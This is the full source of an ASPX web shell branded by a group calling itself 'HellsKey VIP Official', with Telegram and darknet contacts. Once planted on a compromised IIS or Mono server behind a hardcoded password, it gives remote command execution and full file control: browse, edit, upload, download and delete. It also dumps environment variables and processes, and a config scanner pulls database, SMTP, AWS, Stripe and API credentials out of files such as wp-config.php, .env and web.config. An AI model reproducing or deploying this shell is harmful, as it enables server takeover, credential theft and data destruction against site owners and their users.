<%@ Page Language="C#" Debug="false" ValidateRequest="false" EnableViewState="false" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.IO.Compression" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Net" %>
<%@ Import Namespace="System.Net.Sockets" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Text.RegularExpressions" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Data" %>
<%@ Import Namespace="System.Web" %>
<script runat="server">

    // ═══════════════════════════════════════════════════════════════
    //  HellsKey VIP Official — ASPX Shell v3.0
    //  📲 Telegram Admin    : @HellSkeyBreach07
    //  📲 Telegram Channel  : https://t.me/+Ef7j3CZRQkphNjUx
    //  🌐 Darknet Website   : http://afnyji4umhft33ccikqiyiumlpsajwzlvkopdkqgny5pj2rvtkxxptqd.onion
    // ═══════════════════════════════════════════════════════════════

    private const string PASS      = "HellsKey@2026";
    private const string SHELL_VER = "3.0";
    private const string TEAM_NAME = "HellsKey VIP Official";
    private const string TELEGRAM_ADMIN   = "@HellSkeyBreach07";
    private const string TELEGRAM_CHANNEL = "https://t.me/+Ef7j3CZRQkphNjUx";
    private const string DARKNET    = "http://afnyji4umhft33ccikqiyiumlpsajwzlvkopdkqgny5pj2rvtkxxptqd.onion";

    private string currentDir = "";

    // ═══════════════════════════════════════════════════════════════
    //  AUTHENTICATION
    // ═══════════════════════════════════════════════════════════════
    private bool IsAuth() {
        string p = Request["p"] ?? Request.Form["p"] ?? CookieVal("hk_p");
        return p == PASS;
    }

    private string CookieVal(string name) {
        try {
            HttpCookie c = Request.Cookies[name];
            return c != null ? c.Value : "";
        } catch { return ""; }
    }

    // ═══════════════════════════════════════════════════════════════
    //  HELPERS
    // ═══════════════════════════════════════════════════════════════
    private string HtmlEnc(string s) {
        return HttpUtility.HtmlEncode(s ?? "");
    }

    private void Out(string s) {
        Response.Write(s);
    }

    private void SetPlain() {
        Response.ContentType = "text/plain; charset=utf-8";
    }

    private string RunCmd(string cmd, int timeout = 30000) {
        try {
            ProcessStartInfo psi = new ProcessStartInfo();
            if (IsWindows()) {
                psi.FileName = "cmd.exe";
                psi.Arguments = "/c " + cmd;
            } else {
                psi.FileName = "/bin/bash";
                psi.Arguments = "-c \"" + cmd.Replace("\"", "\\\"") + "\"";
            }
            psi.UseShellExecute = false;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.CreateNoWindow = true;
            Process p = Process.Start(psi);
            string outp = p.StandardOutput.ReadToEnd();
            string err = p.StandardError.ReadToEnd();
            p.WaitForExit(timeout);
            return outp + err;
        } catch (Exception ex) { return "ERR: " + ex.Message; }
    }

    private bool IsWindows() {
        return Environment.OSVersion.Platform == PlatformID.Win32NT;
    }

    private string CurrentDir {
        get {
            if (string.IsNullOrEmpty(currentDir)) {
                string cd = Request["cd"];
                if (!string.IsNullOrEmpty(cd)) {
                    try { currentDir = new DirectoryInfo(cd).FullName; }
                    catch { currentDir = Server.MapPath("."); }
                } else {
                    currentDir = Server.MapPath(".");
                }
            }
            return currentDir;
        }
    }

    private string NormPath(string p) {
        if (string.IsNullOrEmpty(p)) return CurrentDir;
        if (!Path.IsPathRooted(p)) return Path.Combine(CurrentDir, p);
        return p;
    }

    private string FileSize(long b) {
        if (b < 1024) return b + " B";
        if (b < 1048576) return (b / 1024.0).ToString("F1") + " KB";
        if (b < 1073741824) return (b / 1048576.0).ToString("F2") + " MB";
        return (b / 1073741824.0).ToString("F2") + " GB";
    }

    // ═══════════════════════════════════════════════════════════════
    //  HEADER / FOOTER (English + Team branding)
    // ═══════════════════════════════════════════════════════════════
    private void WriteHeader(string title) {
        Response.ContentType = "text/html; charset=utf-8";
        Out("<!DOCTYPE html><html lang='en'><head><meta charset='utf-8'>");
        Out("<title>" + HtmlEnc(title) + " — " + TEAM_NAME + "</title>");
        Out("<style>");
        Out("*{box-sizing:border-box;margin:0;padding:0}");
        Out("body{background:#0a0a0f;color:#c8d0d8;font-family:'Segoe UI',monospace;font-size:13px;padding:16px}");
        Out("a{color:#00d9ff;text-decoration:none}a:hover{text-decoration:underline;color:#66e8ff}");
        Out(".hdr{background:linear-gradient(135deg,#001a33,#000a14);border:1px solid #0078D4;border-radius:10px;padding:14px;margin-bottom:14px}");
        Out(".hdr h1{color:#2899f5;font-size:18px;letter-spacing:2px;margin-bottom:6px}");
        Out(".hdr .sub{color:#666;font-size:11px}");
        Out(".hdr .contact{color:#00ff88;font-size:11px;margin-top:4px}");
        Out(".panel{background:#0e0e15;border:1px solid #1c1c25;border-radius:8px;padding:14px;margin-bottom:12px}");
        Out(".panel h2{color:#2899f5;font-size:13px;margin-bottom:10px;letter-spacing:1px}");
        Out("table{width:100%;border-collapse:collapse}");
        Out("th,td{padding:8px;text-align:left;border-bottom:1px solid #1a1a24}");
        Out("th{color:#2899f5;font-size:11px;letter-spacing:1px;background:#0a0a12}");
        Out("tr:hover{background:#0a0a12}");
        Out("input[type=text],input[type=password],textarea,select{background:#000;border:1px solid #333;color:#00d9ff;padding:8px;border-radius:4px;font-family:monospace;font-size:12px;width:100%}");
        Out("textarea{min-height:200px;font-size:12px;line-height:1.4}");
        Out("input:focus,textarea:focus{outline:none;border-color:#2899f5}");
        Out("button{background:linear-gradient(135deg,#0078D4,#004b87);color:#fff;border:none;padding:10px 18px;border-radius:6px;font-weight:bold;cursor:pointer;font-size:12px;letter-spacing:1px}");
        Out("button:hover{background:linear-gradient(135deg,#2899f5,#0078D4)}");
        Out("button.red{background:linear-gradient(135deg,#c9302c,#7a1a18)}");
        Out("button.green{background:linear-gradient(135deg,#00aa55,#006633)}");
        Out("pre{background:#000;color:#00ff88;padding:14px;border-radius:6px;overflow:auto;font-family:'JetBrains Mono','Consolas',monospace;font-size:12px;max-height:600px;white-space:pre-wrap;word-break:break-all}");
        Out(".dir{color:#00ff88;font-weight:bold}");
        Out(".file{color:#c8d0d8}");
        Out(".size{color:#666;font-size:11px}");
        Out(".btn-line{display:flex;gap:8px;flex-wrap:wrap;margin-bottom:10px}");
        Out(".btn-line a{display:inline-block;padding:6px 12px;background:#0e0e15;border:1px solid #1c1c25;border-radius:4px;color:#00d9ff;font-size:11px}");
        Out(".btn-line a:hover{background:#1c1c25;border-color:#2899f5}");
        Out("</style></head><body>");
        Out("<div class='hdr'>");
        Out("<h1>👁‍🗨 " + TEAM_NAME + " — ASPX Shell v" + SHELL_VER + "</h1>");
        Out("<div class='sub'>Target: " + HtmlEnc(Request.Url.Host) + " · User: " + HtmlEnc(Environment.UserName) + " · Server: " + HtmlEnc(Environment.OSVersion.ToString()) + "</div>");
        Out("<div class='contact'>📲 Admin: " + TELEGRAM_ADMIN + "  ·  📢 Channel: <a href='" + TELEGRAM_CHANNEL + "'>" + TELEGRAM_CHANNEL + "</a></div>");
        Out("<div class='contact'>🌐 Darknet: <a href='" + DARKNET + "'>" + DARKNET + "</a></div>");
        Out("</div>");
    }

    private void WriteFooter() {
        Out("<div style='text-align:center;color:#333;font-size:11px;margin-top:20px;padding-top:10px;border-top:1px solid #1c1c25'>");
        Out("— " + TEAM_NAME + " · Aspx Shell v" + SHELL_VER + " · " + TELEGRAM_ADMIN + " —");
        Out("</div></body></html>");
    }

    // ═══════════════════════════════════════════════════════════════
    //  NAV BAR
    // ═══════════════════════════════════════════════════════════════
    private void WriteNav(string cd) {
        string b = Request.Url.AbsolutePath + "?p=" + PASS + "&cd=" + HttpUtility.UrlEncode(cd);
        Out("<div class='btn-line'>");
        Out("<a href='" + b + "'>📁 Files</a>");
        Out("<a href='" + b + "&a=cmd'>💻 Terminal</a>");
        Out("<a href='" + b + "&a=upload'>⬆️ Upload</a>");
        Out("<a href='" + b + "&a=info'>ℹ️ System Info</a>");
        Out("<a href='" + b + "&a=ps'>⚙️ Processes</a>");
        Out("<a href='" + b + "&a=net'>🌐 Network</a>");
        Out("<a href='" + b + "&a=find'>🔍 Find Files</a>");
        Out("<a href='" + b + "&a=grep'>📝 Grep Content</a>");
        Out("<a href='" + b + "&a=zip'>📦 Compress</a>");
        Out("<a href='" + b + "&a=unzip'>📦 Decompress</a>");
        Out("<a href='" + b + "&a=smtp'>📧 SMTP/Config Scan</a>");
        Out("</div>");
    }

    // ═══════════════════════════════════════════════════════════════
    //  FILE BROWSER
    // ═══════════════════════════════════════════════════════════════
    private void ShowFiles() {
        WriteHeader("File Manager — " + CurrentDir);
        WriteNav(CurrentDir);

        // Breadcrumb
        Out("<div class='panel'><h2>📁 " + HtmlEnc(CurrentDir) + "</h2>");
        string parent = Directory.GetParent(CurrentDir) != null ? Directory.GetParent(CurrentDir).FullName : CurrentDir;
        string b = Request.Url.AbsolutePath + "?p=" + PASS;
        Out("<div class='btn-line'>");
        Out("<a href='" + b + "&cd=" + HttpUtility.UrlEncode(parent) + "'>⬆️ .. (parent)</a>");
        Out("<a href='" + b + "&cd=" + HttpUtility.UrlEncode("/") + "'>/ root</a>");
        Out("<a href='" + b + "&cd=" + HttpUtility.UrlEncode(Server.MapPath(".")) + "'>📁 webroot</a>");
        Out("</div></div>");

        // Table
        try {
            Out("<div class='panel'><h2>Directory Listing</h2>");
            Out("<table><thead><tr><th>Name</th><th>Size</th><th>Modified</th><th>Actions</th></tr></thead><tbody>");

            DirectoryInfo di = new DirectoryInfo(CurrentDir);
            DirectoryInfo[] dirs = di.GetDirectories();
            FileInfo[] files = di.GetFiles();

            Array.Sort(dirs, (a, b2) => string.Compare(a.Name, b2.Name, StringComparison.OrdinalIgnoreCase));
            Array.Sort(files, (a, b2) => string.Compare(a.Name, b2.Name, StringComparison.OrdinalIgnoreCase));

            foreach (DirectoryInfo d in dirs) {
                try {
                    string dd = d.FullName;
                    Out("<tr><td class='dir'>📁 <a href='" + b + "&cd=" + HttpUtility.UrlEncode(dd) + "'>" + HtmlEnc(d.Name) + "/</a></td>");
                    Out("<td class='size'>DIR</td>");
                    Out("<td class='size'>" + d.LastWriteTime.ToString("yyyy-MM-dd HH:mm") + "</td>");
                    Out("<td><a href='" + b + "&cd=" + HttpUtility.UrlEncode(CurrentDir) + "&rm=" + HttpUtility.UrlEncode(d.Name) + "' onclick=\"return confirm('Delete " + HtmlEnc(d.Name) + "?')\" style='color:#ff5566'>✖</a> ");
                    Out("<a href='" + b + "&zip=" + HttpUtility.UrlEncode(d.FullName) + "' style='color:#ffd700'>📦</a></td></tr>");
                } catch { }
            }

            foreach (FileInfo f in files) {
                try {
                    string fpath = f.FullName;
                    Out("<tr><td class='file'>📄 <a href='" + b + "&cd=" + HttpUtility.UrlEncode(CurrentDir) + "&view=" + HttpUtility.UrlEncode(f.Name) + "'>" + HtmlEnc(f.Name) + "</a></td>");
                    Out("<td class='size'>" + FileSize(f.Length) + "</td>");
                    Out("<td class='size'>" + f.LastWriteTime.ToString("yyyy-MM-dd HH:mm") + "</td>");
                    Out("<td>");
                    Out("<a href='" + b + "&cd=" + HttpUtility.UrlEncode(CurrentDir) + "&edit=" + HttpUtility.UrlEncode(f.Name) + "'>✏️</a> ");
                    Out("<a href='" + b + "&cd=" + HttpUtility.UrlEncode(CurrentDir) + "&dl=" + HttpUtility.UrlEncode(f.Name) + "'>⬇️</a> ");
                    Out("<a href='" + b + "&cd=" + HttpUtility.UrlEncode(CurrentDir) + "&rm=" + HttpUtility.UrlEncode(f.Name) + "' onclick=\"return confirm('Delete " + HtmlEnc(f.Name) + "?')\" style='color:#ff5566'>✖</a>");
                    Out("</td></tr>");
                } catch { }
            }

            Out("</tbody></table></div>");
        } catch (Exception ex) {
            Out("<div class='panel'><pre>ERR: " + HtmlEnc(ex.Message) + "</pre></div>");
        }

        // Quick actions
        Out("<div class='panel'><h2>Quick Actions</h2>");
        Out("<form method='GET' style='display:flex;gap:8px;margin-bottom:8px'>");
        Out("<input type='hidden' name='p' value='" + PASS + "'/>");
        Out("<input type='hidden' name='cd' value='" + HtmlEnc(CurrentDir) + "'/>");
        Out("<input type='hidden' name='a' value='mkdir'/>");
        Out("<input type='text' name='name' placeholder='New directory name...'/>");
        Out("<button type='submit'>📁 Create Dir</button>");
        Out("</form></div>");

        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  VIEW FILE
    // ═══════════════════════════════════════════════════════════════
    private void ViewFile(string filename) {
        string path = NormPath(filename);
        WriteHeader("View: " + filename);
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>📄 " + HtmlEnc(filename) + "</h2>");
        try {
            FileInfo f = new FileInfo(path);
            Out("<div style='color:#666;margin-bottom:8px'>Size: " + FileSize(f.Length) + " · Modified: " + f.LastWriteTime + "</div>");
            if (f.Length > 500000) {
                Out("<pre>File too large (" + FileSize(f.Length) + ") — use Download</pre>");
            } else {
                string content = File.ReadAllText(path);
                Out("<pre>" + HtmlEnc(content) + "</pre>");
            }
        } catch (Exception ex) {
            Out("<pre>ERR: " + HtmlEnc(ex.Message) + "</pre>");
        }
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  EDIT FILE
    // ═══════════════════════════════════════════════════════════════
    private void EditFile(string filename) {
        string path = NormPath(filename);
        string content = "";
        try { content = File.ReadAllText(path); } catch { }
        WriteHeader("Edit: " + filename);
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>✏️ Edit: " + HtmlEnc(filename) + "</h2>");
        Out("<form method='POST' action='" + Request.Url.AbsolutePath + "?p=" + PASS + "'>");
        Out("<input type='hidden' name='cd' value='" + HtmlEnc(CurrentDir) + "'/>");
        Out("<input type='hidden' name='save' value='" + HtmlEnc(filename) + "'/>");
        Out("<textarea name='content'>" + HtmlEnc(content) + "</textarea>");
        Out("<div style='margin-top:10px'><button type='submit'>💾 Save</button></div>");
        Out("</form></div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  UPLOAD FILE
    // ═══════════════════════════════════════════════════════════════
    private void UploadForm() {
        WriteHeader("Upload File");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>⬆️ Upload to: " + HtmlEnc(CurrentDir) + "</h2>");
        Out("<form method='POST' enctype='multipart/form-data' action='" + Request.Url.AbsolutePath + "?p=" + PASS + "&up=1'>");
        Out("<input type='hidden' name='cd' value='" + HtmlEnc(CurrentDir) + "'/>");
        Out("<input type='file' name='file' style='background:#000;color:#00d9ff;padding:8px;border:1px solid #333;border-radius:4px;width:100%'/>");
        Out("<div style='margin-top:10px'><button type='submit'>⬆️ Upload</button></div>");
        Out("</form></div>");
        WriteFooter();
    }

    private void HandleUpload() {
        WriteHeader("Upload Result");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>⬆️ Upload Result</h2>");
        try {
            if (Request.Files.Count == 0) {
                Out("<pre>No file</pre>");
            } else {
                HttpPostedFile f = Request.Files[0];
                if (f.ContentLength > 0) {
                    string dest = Path.Combine(CurrentDir, Path.GetFileName(f.FileName));
                    f.SaveAs(dest);
                    Out("<pre>✓ Uploaded: " + HtmlEnc(f.FileName) + " (" + FileSize(f.ContentLength) + ")\n→ " + HtmlEnc(dest) + "</pre>");
                } else {
                    Out("<pre>Empty file</pre>");
                }
            }
        } catch (Exception ex) {
            Out("<pre>ERR: " + HtmlEnc(ex.Message) + "</pre>");
        }
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  DOWNLOAD FILE
    // ═══════════════════════════════════════════════════════════════
    private void DownloadFile(string filename) {
        string path = NormPath(filename);
        try {
            if (!File.Exists(path)) { Response.Write("File not found"); return; }
            Response.Clear();
            Response.ContentType = "application/octet-stream";
            Response.AddHeader("Content-Disposition", "attachment; filename=\"" + Path.GetFileName(path) + "\"");
            Response.TransmitFile(path);
            Response.End();
        } catch (Exception ex) { Response.Write("ERR: " + ex.Message); }
    }

    // ═══════════════════════════════════════════════════════════════
    //  TERMINAL
    // ═══════════════════════════════════════════════════════════════
    private void ShowTerminal() {
        WriteHeader("Terminal");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>💻 Command Execution</h2>");
        Out("<form method='POST' action='" + Request.Url.AbsolutePath + "?p=" + PASS + "'>");
        Out("<input type='hidden' name='cd' value='" + HtmlEnc(CurrentDir) + "'/>");
        Out("<input type='text' name='cmd' placeholder='Enter command (id, ls, cat /etc/passwd...)' autofocus/>");
        Out("<div style='margin-top:8px'><button type='submit'>▶ Execute</button></div>");
        Out("</form>");

        string cmd = Request.Form["cmd"];
        if (!string.IsNullOrEmpty(cmd)) {
            Out("<h2 style='margin-top:16px'>▶ " + HtmlEnc(cmd) + "</h2>");
            string workdir = CurrentDir;
            string fullcmd = "cd \"" + workdir + "\" && " + cmd;
            string outp = RunCmd(fullcmd);
            Out("<pre>" + HtmlEnc(outp) + "</pre>");
        }
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  SYSTEM INFO
    // ═══════════════════════════════════════════════════════════════
    private void ShowInfo() {
        WriteHeader("System Information");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>ℹ️ System Information</h2>");
        StringBuilder sb = new StringBuilder();
        sb.AppendLine("=== IDENTITY ===");
        sb.AppendLine("User        : " + Environment.UserName);
        sb.AppendLine("Machine     : " + Environment.MachineName);
        sb.AppendLine("Domain      : " + Environment.UserDomainName);
        sb.AppendLine("Process ID  : " + Process.GetCurrentProcess().Id);
        sb.AppendLine("Working Dir : " + Environment.CurrentDirectory);
        sb.AppendLine();
        sb.AppendLine("=== OS ===");
        sb.AppendLine("OS Version  : " + Environment.OSVersion);
        sb.AppendLine("Platform    : " + Environment.OSVersion.Platform);
        sb.AppendLine("64-bit      : " + Environment.Is64BitOperatingSystem);
        sb.AppendLine("64-bit Proc : " + Environment.Is64BitProcess);
        sb.AppendLine("CPU Count   : " + Environment.ProcessorCount);
        sb.AppendLine("Memory Used : " + (GC.GetTotalMemory(false) / 1048576) + " MB");
        sb.AppendLine();
        sb.AppendLine("=== RUNTIME ===");
        sb.AppendLine(".NET Version: " + Environment.Version);
        sb.AppendLine("Server Var  : " + HttpContext.Current.Server);
        sb.AppendLine();
        sb.AppendLine("=== NETWORK ===");
        try {
            sb.AppendLine("Hostname    : " + Dns.GetHostName());
            foreach (IPAddress ip in Dns.GetHostAddresses(Dns.GetHostName())) {
                sb.AppendLine("IP          : " + ip.ToString());
            }
        } catch { }
        sb.AppendLine();
        sb.AppendLine("=== ENVIRONMENT VARIABLES ===");
        try {
            IDictionary vars = Environment.GetEnvironmentVariables();
            foreach (DictionaryEntry de in vars) {
                sb.AppendLine(de.Key + "=" + de.Value);
            }
        } catch { }
        Out("<pre>" + HtmlEnc(sb.ToString()) + "</pre>");
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  PROCESSES
    // ═══════════════════════════════════════════════════════════════
    private void ShowProcesses() {
        WriteHeader("Processes");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>⚙️ Running Processes</h2>");
        try {
            StringBuilder sb = new StringBuilder();
            sb.AppendLine(string.Format("{0,-8} {1,-20} {2,-12} {3}", "PID", "NAME", "MEM(MB)", "STARTED"));
            sb.AppendLine(new string('-', 70));
            foreach (Process p in Process.GetProcesses()) {
                try {
                    sb.AppendLine(string.Format("{0,-8} {1,-20} {2,-12} {3}",
                        p.Id, p.ProcessName.PadRight(20),
                        (p.WorkingSet64 / 1048576).ToString(),
                        p.StartTime.ToString("HH:mm:ss")));
                } catch { }
            }
            Out("<pre>" + HtmlEnc(sb.ToString()) + "</pre>");
        } catch (Exception ex) { Out("<pre>ERR: " + HtmlEnc(ex.Message) + "</pre>"); }
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  NETWORK
    // ═══════════════════════════════════════════════════════════════
    private void ShowNetwork() {
        WriteHeader("Network");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>🌐 Network Information</h2>");
        string cmd = IsWindows() ? "netstat -an" : "netstat -tulpn 2>/dev/null || netstat -tuln 2>/dev/null || ss -tulpn 2>/dev/null";
        string outp = RunCmd(cmd);
        Out("<pre>" + HtmlEnc(outp) + "</pre>");
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  FIND FILES
    // ═══════════════════════════════════════════════════════════════
    private void ShowFind() {
        WriteHeader("Find Files");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>🔍 Find Files</h2>");
        Out("<form method='GET' action='" + Request.Url.AbsolutePath + "'>");
        Out("<input type='hidden' name='p' value='" + PASS + "'/>");
        Out("<input type='hidden' name='cd' value='" + HtmlEnc(CurrentDir) + "'/>");
        Out("<input type='hidden' name='a' value='find'/>");
        Out("<input type='text' name='q' placeholder='Pattern (e.g. *.conf, config, .env)'/>");
        Out("<div style='margin-top:8px'><button type='submit'>🔍 Search</button></div>");
        Out("</form>");

        string q = Request["q"];
        if (!string.IsNullOrEmpty(q)) {
            string cmd = "find \"" + CurrentDir + "\" -name \"" + q.Replace("\"", "") + "\" 2>/dev/null | head -100";
            string outp = RunCmd(cmd);
            Out("<h2 style='margin-top:16px'>Results for: " + HtmlEnc(q) + "</h2>");
            Out("<pre>" + HtmlEnc(string.IsNullOrEmpty(outp) ? "(no matches)" : outp) + "</pre>");
        }
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  GREP CONTENT
    // ═══════════════════════════════════════════════════════════════
    private void ShowGrep() {
        WriteHeader("Grep Content");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>📝 Search File Contents</h2>");
        Out("<form method='GET' action='" + Request.Url.AbsolutePath + "'>");
        Out("<input type='hidden' name='p' value='" + PASS + "'/>");
        Out("<input type='hidden' name='cd' value='" + HtmlEnc(CurrentDir) + "'/>");
        Out("<input type='hidden' name='a' value='grep'/>");
        Out("<input type='text' name='q' placeholder='Text to find (e.g. password, DB_PASS...)'/>");
        Out("<div style='margin-top:8px'><button type='submit'>📝 Grep</button></div>");
        Out("</form>");

        string q = Request["q"];
        if (!string.IsNullOrEmpty(q)) {
            string cmd = "grep -rn --include='*.conf' --include='*.php' --include='*.env' --include='*.xml' --include='*.config' --include='*.txt' --include='*.json' --include='*.ini' '" + q.Replace("'", "") + "' \"" + CurrentDir + "\" 2>/dev/null | head -100";
            string outp = RunCmd(cmd);
            Out("<h2 style='margin-top:16px'>Matches for: " + HtmlEnc(q) + "</h2>");
            Out("<pre>" + HtmlEnc(string.IsNullOrEmpty(outp) ? "(no matches)" : outp) + "</pre>");
        }
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  ZIP / UNZIP
    // ═══════════════════════════════════════════════════════════════
    private void HandleZip(string src) {
        WriteHeader("Compress");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>📦 Compress</h2>");
        try {
            string zipname = Path.Combine(CurrentDir, Path.GetFileName(src) + "_" + DateTime.Now.ToString("yyyyMMddHHmmss") + ".zip");
            ZipFile.CreateFromDirectory(src, zipname, CompressionLevel.Optimal, true);
            Out("<pre>✓ Created: " + HtmlEnc(zipname) + " (" + FileSize(new FileInfo(zipname).Length) + ")</pre>");
        } catch (Exception ex) { Out("<pre>ERR: " + HtmlEnc(ex.Message) + "</pre>"); }
        Out("</div>");
        WriteFooter();
    }

    private void HandleUnzip(string zip) {
        WriteHeader("Decompress");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>📦 Decompress</h2>");
        try {
            string dest = CurrentDir;
            ZipFile.ExtractToDirectory(zip, dest, true);
            Out("<pre>✓ Extracted to: " + HtmlEnc(dest) + "</pre>");
        } catch (Exception ex) { Out("<pre>ERR: " + HtmlEnc(ex.Message) + "</pre>"); }
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  SMTP / CONFIG SCAN
    // ═══════════════════════════════════════════════════════════════
    private void ShowSmtpScan() {
        WriteHeader("SMTP / Config Scan");
        WriteNav(CurrentDir);
        Out("<div class='panel'><h2>📧 Config File Scanner</h2>");
        Out("<p style='color:#666;margin-bottom:10px'>Search for SMTP / DB / API credentials in config files</p>");

        string[] patterns = new string[] {
            "\\.env$", "wp-config\\.php$", "configuration\\.php$", "config\\.php$",
            "settings\\.php$", "config\\.json$", "config\\.yml$", "config\\.xml$",
            "config\\.ini$", "web\\.config$", "appsettings\\.json$"
        };

        StringBuilder sb = new StringBuilder();
        string findcmd = "find \"" + CurrentDir + "\" -maxdepth 6 -type f -name '*.env' -o -name 'wp-config.php' -o -name 'configuration.php' -o -name 'config.php' -o -name 'config.json' -o -name 'config.yml' -o -name 'config.xml' -o -name 'config.ini' -o -name 'web.config' -o -name 'appsettings.json' 2>/dev/null | head -50";
        string found = RunCmd(findcmd);
        string[] files = found.Split('\n');

        int count = 0;
        foreach (string f in files) {
            string f2 = f.Trim();
            if (f2 == "") continue;
            if (!File.Exists(f2)) continue;
            count++;
            sb.AppendLine("═══ " + f2 + " ═══");
            try {
                string content = File.ReadAllText(f2);
                string outp = RunCmd("grep -iE '(host|port|user|pass|smtp|mail|db_|database|aws|stripe|api_key|secret)' \"" + f2 + "\" 2>/dev/null | head -20");
                sb.AppendLine(outp);
            } catch { }
            sb.AppendLine();
        }

        sb.Insert(0, "Found " + count + " config files\n\n");
        Out("<pre>" + HtmlEnc(sb.ToString()) + "</pre>");
        Out("</div>");
        WriteFooter();
    }

    // ═══════════════════════════════════════════════════════════════
    //  DELETE / MKDIR
    // ═══════════════════════════════════════════════════════════════
    private void HandleDelete(string name) {
        string path = Path.Combine(CurrentDir, name);
        try {
            if (Directory.Exists(path)) Directory.Delete(path, true);
            else if (File.Exists(path)) File.Delete(path);
            Response.Redirect(Request.Url.AbsolutePath + "?p=" + PASS + "&cd=" + HttpUtility.UrlEncode(CurrentDir));
        } catch (Exception ex) {
            WriteHeader("Delete Error");
            Out("<pre>ERR: " + HtmlEnc(ex.Message) + "</pre>");
            WriteFooter();
        }
    }

    private void HandleMkdir(string name) {
        try {
            string path = Path.Combine(CurrentDir, name);
            Directory.CreateDirectory(path);
            Response.Redirect(Request.Url.AbsolutePath + "?p=" + PASS + "&cd=" + HttpUtility.UrlEncode(CurrentDir));
        } catch (Exception ex) {
            WriteHeader("Mkdir Error");
            Out("<pre>ERR: " + HtmlEnc(ex.Message) + "</pre>");
            WriteFooter();
        }
    }

    // ═══════════════════════════════════════════════════════════════
    //  MAIN
    // ═══════════════════════════════════════════════════════════════
    protected void Page_Load(object sender, EventArgs e) {
        if (!IsAuth()) {
            Response.ContentType = "text/html";
            Out("<!DOCTYPE html><html><head><title>HellsKey</title></head><body style='background:#0a0a0f;color:#c8d0d8;font-family:monospace;padding:40px;text-align:center'>");
            Out("<h1 style='color:#2899f5'>👁‍🗨 " + TEAM_NAME + "</h1>");
            Out("<p style='color:#666;margin:20px 0'>Authentication required</p>");
            Out("<form method='GET'><input type='password' name='p' placeholder='password' style='background:#000;border:1px solid #333;color:#00d9ff;padding:10px;border-radius:4px;font-size:14px'/><button type='submit' style='background:#0078D4;color:#fff;border:none;padding:10px 20px;border-radius:4px;margin-left:8px;font-weight:bold'>Login</button></form>");
            Out("<p style='color:#333;font-size:11px;margin-top:30px'>" + TELEGRAM_ADMIN + " · " + TELEGRAM_CHANNEL + "</p>");
            Out("</body></html>");
            Response.End();
            return;
        }

        // Handle POST actions first
        if (Request.HttpMethod == "POST") {
            if (!string.IsNullOrEmpty(Request.Form["save"])) {
                string savefile = Path.Combine(CurrentDir, Request.Form["save"]);
                try { File.WriteAllText(savefile, Request.Form["content"] ?? ""); } catch { }
                Response.Redirect(Request.Url.AbsolutePath + "?p=" + PASS + "&cd=" + HttpUtility.UrlEncode(CurrentDir) + "&edit=" + HttpUtility.UrlEncode(Request.Form["save"]));
                return;
            }
            if (!string.IsNullOrEmpty(Request.Form["cmd"])) {
                ShowTerminal();
                return;
            }
        }

        // Handle GET actions
        string action = Request["a"] ?? "";
        string cd = Request["cd"] ?? "";
        if (!string.IsNullOrEmpty(cd)) currentDir = cd;

        // File operations
        if (!string.IsNullOrEmpty(Request["view"])) { ViewFile(Request["view"]); return; }
        if (!string.IsNullOrEmpty(Request["edit"])) { EditFile(Request["edit"]); return; }
        if (!string.IsNullOrEmpty(Request["dl"])) { DownloadFile(Request["dl"]); return; }
        if (!string.IsNullOrEmpty(Request["rm"])) { HandleDelete(Request["rm"]); return; }
        if (!string.IsNullOrEmpty(Request["zip"])) { HandleZip(Request["zip"]); return; }
        if (!string.IsNullOrEmpty(Request["unzip"])) { HandleUnzip(Request["unzip"]); return; }
        if (!string.IsNullOrEmpty(Request["up"])) { HandleUpload(); return; }

        // Actions
        switch (action) {
            case "cmd":     ShowTerminal(); return;
            case "upload":  UploadForm(); return;
            case "info":    ShowInfo(); return;
            case "ps":      ShowProcesses(); return;
            case "net":     ShowNetwork(); return;
            case "find":    ShowFind(); return;
            case "grep":    ShowGrep(); return;
            case "zip":     ShowFiles(); return;
            case "unzip":   ShowFiles(); return;
            case "mkdir":
                if (!string.IsNullOrEmpty(Request["name"])) { HandleMkdir(Request["name"]); return; }
                ShowFiles(); return;
            case "smtp":    ShowSmtpScan(); return;
            default:        ShowFiles(); return;
        }
    }

</script>
